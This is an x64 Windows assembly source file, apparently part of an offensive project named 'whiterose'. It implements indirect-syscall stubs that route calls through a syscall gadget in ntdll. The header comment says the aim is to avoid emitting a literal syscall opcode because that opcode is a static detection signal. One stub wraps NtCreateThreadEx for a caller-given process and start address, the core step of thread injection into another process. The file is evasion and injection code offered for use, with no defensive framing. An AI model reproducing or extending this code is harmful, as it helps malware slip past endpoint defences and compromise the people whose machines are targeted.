/* Indirect-syscall dispatcher for x64 Windows (whiterose, Phase 5).
 *
 * The raw `syscall` (0F 05) opcode is itself a static signal, so it is never
 * emitted here. Instead the caller resolves a `syscall; ret` gadget inside
 * ntdll (wr_sys_resolve_gadget) and passes its address as the first argument;
 * these stubs redirect execution to that gadget. The instruction stream below
 * therefore contains jmp/call to a register, never a literal syscall.
 *
 * Not runtime-validated until tested in the VM.
 */
    .intel_syntax noprefix
    .text

/* int32_t wr_sys_dispatch(gadget, ssn, a1..a6).
 * In: rcx = gadget, edx = ssn, r8 = a1, r9 = a2, [rsp+0x28]=a3,
 *     [rsp+0x30]=a4, [rsp+0x38]=a5, [rsp+0x40]=a6.
 * The gadget is `syscall; ret`: rsp is left untouched so its `ret` returns to
 * our caller. */
    .globl wr_sys_dispatch
wr_sys_dispatch:
    mov    r11, rcx          /* r11 = gadget */
    mov    eax, edx          /* eax = ssn */
    mov    r10, r8           /* r10 = a1 */
    mov    rdx, r9           /* rdx = a2 */
    mov    r8,  [rsp+0x28]   /* r8  = a3 */
    mov    r9,  [rsp+0x30]   /* r9  = a4 */
    mov    rcx, [rsp+0x38]   /* rcx = a5 */
    mov    [rsp+0x28], rcx   /* arg5 = a5 */
    mov    rcx, [rsp+0x40]   /* rcx = a6 */
    mov    [rsp+0x30], rcx   /* arg6 = a6 */
    jmp    r11               /* -> ntdll syscall; ret */

/* int32_t wr_sys_create_thread(gadget, ssn, thread_handle, access, process,
 *                              start, argument).
 * NtCreateThreadEx takes 11 args: ObjectAttributes (arg3) is NULL and args
 * 7..11 (CreateFlags/ZeroBits/StackSize/MaximumStackSize/AttributeList) are
 * NULL/0. A frame is allocated for args 5..11, then a `call` enters the gadget
 * so its `ret` lands back here to restore the frame. */
    .globl wr_sys_create_thread
wr_sys_create_thread:
    sub    rsp, 0x60
    mov    r11, rcx          /* r11 = gadget */
    mov    eax, edx          /* eax = ssn */
    mov    r10, r8           /* r10 = thread_handle */
    mov    rdx, r9           /* rdx = access */
    xor    r8, r8            /* arg3 = ObjectAttributes = NULL */
    mov    r9,  [rsp+0x88]   /* r9  = process */
    mov    rcx, [rsp+0x90]   /* rcx = start */
    mov    [rsp+0x20], rcx   /* arg5 = start */
    mov    rcx, [rsp+0x98]   /* rcx = argument */
    mov    [rsp+0x28], rcx   /* arg6 = argument */
    xor    rcx, rcx
    mov    [rsp+0x30], rcx   /* arg7  = CreateFlags = 0 */
    mov    [rsp+0x38], rcx   /* arg8  = ZeroBits = 0 */
    mov    [rsp+0x40], rcx   /* arg9  = StackSize = 0 */
    mov    [rsp+0x48], rcx   /* arg10 = MaximumStackSize = 0 */
    mov    [rsp+0x50], rcx   /* arg11 = AttributeList = NULL */
    call   r11               /* -> ntdll syscall; ret, returns here */
    add    rsp, 0x60
    ret
